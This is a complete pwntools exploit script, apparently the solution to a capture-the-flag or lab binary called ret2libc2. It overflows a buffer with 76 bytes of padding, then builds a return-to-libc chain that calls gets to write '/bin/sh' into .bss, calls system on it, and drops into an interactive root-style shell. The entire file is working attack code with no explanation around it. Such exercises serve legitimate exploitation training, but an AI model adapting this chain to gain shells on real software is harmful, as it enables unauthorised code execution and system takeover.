from pwn import *
import time
from common import plt_address
context.arch = 'i386'
context.log_level = 'info'
elf = ELF('./bin/ret2libc2', checksec=False)
p = process(elf.path, stdin=PTY, stdout=PTY)
rop = ROP(elf)
pop_ebx = elf.sym.gadget_pop_ebx
dst = elf.bss() + 0x100
payload = flat(
    b'A' * 76,
    plt_address(elf.path, 'gets'), pop_ebx, dst,
    plt_address(elf.path, 'system'), plt_address(elf.path, 'exit'), dst, 0,
)
p.recvuntil(b'input:')
p.sendline(payload)
p.sendline(b'/bin/sh')
p.recvuntil(b'# ')
p.interactive()









